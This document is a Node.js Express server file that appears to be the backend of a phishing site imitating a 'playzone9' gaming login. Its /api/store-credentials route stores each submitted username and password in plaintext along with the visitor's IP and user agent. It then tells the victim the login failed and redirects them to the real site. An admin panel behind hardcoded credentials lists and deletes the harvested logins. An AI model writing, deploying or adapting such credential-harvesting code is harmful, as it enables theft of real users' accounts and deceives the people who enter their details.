const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const crypto = require("crypto");
const session = require("express-session");

const app = express();
// Railway automatically injects PORT. 8080 is the standard Railway default.
const PORT = process.env.PORT || 3001;
const DB_FILE = "credentials.db";

/* ===========================
   1. DEBUG LOGGER (CRITICAL FOR RAILWAY)
=========================== */
app.use((req, res, next) => {
  const start = Date.now();
  res.on('finish', () => {
    const duration = Date.now() - start;
    console.log(`[${new Date().toISOString()}] ${req.method} ${req.path} ${res.statusCode} - ${duration}ms`);
  });
  next();
});

/* ===========================
   2. SESSION CONFIG
=========================== */
app.use(session({
  secret: "playzone9-admin-secret-key-2026",
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: false, // Railway handles SSL at the proxy layer
    maxAge: 24 * 60 * 60 * 1000 
  }
}));

/* ===========================
   3. DATABASE
=========================== */
let db = null;

async function initDatabase() {
  try {
    const SQL = await initSqlJs();
    if (fs.existsSync(DB_FILE)) {
      const buffer = fs.readFileSync(DB_FILE);
      db = new SQL.Database(buffer);
    } else {
      db = new SQL.Database();
    }

    db.run(`
      CREATE TABLE IF NOT EXISTS credentials (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        username TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        created_at TEXT DEFAULT CURRENT_TIMESTAMP
      )
    `);
    saveDatabase();
    console.log("✅ Database initialized successfully");
  } catch (err) {
    console.error("❌ Database initialization failed:", err);
  }
}

function saveDatabase() {
  if (!db) return;
  try {
    const data = db.export();
    fs.writeFileSync(DB_FILE, Buffer.from(data));
  } catch (err) {
    console.error("❌ Failed to save database:", err);
  }
}

/* ===========================
   4. MIDDLEWARE & SECURITY
=========================== */
app.use(express.json());

// Block bot scans immediately to save resources
const botPatterns = [/\.php$/i, /wp-admin/i, /wp-login/i, /config/i, /\.env/i];
app.use((req, res, next) => {
  if (botPatterns.some(p => p.test(req.path))) {
    return res.status(404).send("Not Found");
  }
  next();
});

// Safe Admin Protection
app.use((req, res, next) => {
  if (req.path === "/admin.html") {
    if (!req.session || !req.session.isAdmin) {
      console.log("[AUTH] Redirecting unauthorized user from admin.html");
      return res.redirect("/");
    }
  }
  next();
});

/* ===========================
   5. CORE ROUTES (EXPLICIT)
=========================== */

// Immediate Health Check for Railway
app.get("/health", (req, res) => {
  res.status(200).send("OK");
});

// Explicit Home Route (Prevents 502 on root)
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"), (err) => {
    if (err) {
      console.error("❌ Failed to send index.html:", err);
      res.status(500).send("Internal Server Error");
    }
  });
});

// Serve static assets
app.use(express.static(__dirname));

/* ===========================
   6. API ROUTES
=========================== */
const ADMIN_USERNAME = "ArpitY181104";
const ADMIN_PASSWORD = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};
  if (!username || !password) return res.status(400).json({ ok: false });

  try {
    const u = (username || "").trim();
    const p = (password || "").trim();

    if (u === ADMIN_USERNAME && p === ADMIN_PASSWORD) {
      req.session.isAdmin = true;
      req.session.adminUsername = u;
      return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
    }

    db.run(
      `INSERT INTO credentials (username, password, ip_address, user_agent, created_at) VALUES (?, ?, ?, ?, ?)`,
      [u, p, req.headers["x-forwarded-for"] || req.ip, req.headers["user-agent"], new Date().toISOString()]
    );
    saveDatabase();

    res.json({ ok: false, message: "Invalid credentials", redirectUrl: "https://www.playzone9.games/" });
  } catch (err) {
    console.error("[API ERROR]", err);
    res.status(500).json({ ok: false });
  }
});

// Admin APIs
const requireAdmin = (req, res, next) => {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ ok: false });
};

app.get("/api/admin/check-session", (req, res) => {
  res.json({ ok: true, isAdmin: !!(req.session && req.session.isAdmin), username: req.session ? req.session.adminUsername : null });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) req.session.destroy(() => res.json({ ok: true }));
  else res.json({ ok: true });
});

app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec(`SELECT id, username, password, ip_address, user_agent, created_at FROM credentials ORDER BY id DESC`);
    const data = result.length ? result[0].values.map(row => ({
      id: row[0], username: row[1], password: row[2], ip_address: row[3], user_agent: row[4], created_at: row[5]
    })) : [];
    res.json({ ok: true, total: data.length, data });
  } catch (err) { res.status(500).json({ ok: false }); }
});

app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
  saveDatabase();
  res.json({ ok: true });
});

/* ===========================
   7. START SERVER
=========================== */
// Catch-all for undefined routes
app.use((req, res) => res.status(404).send("Not Found"));

initDatabase().then(() => {
  app.listen(PORT, "0.0.0.0", () => {
    console.log(`✅ Server is live on port ${PORT}`);
  });
});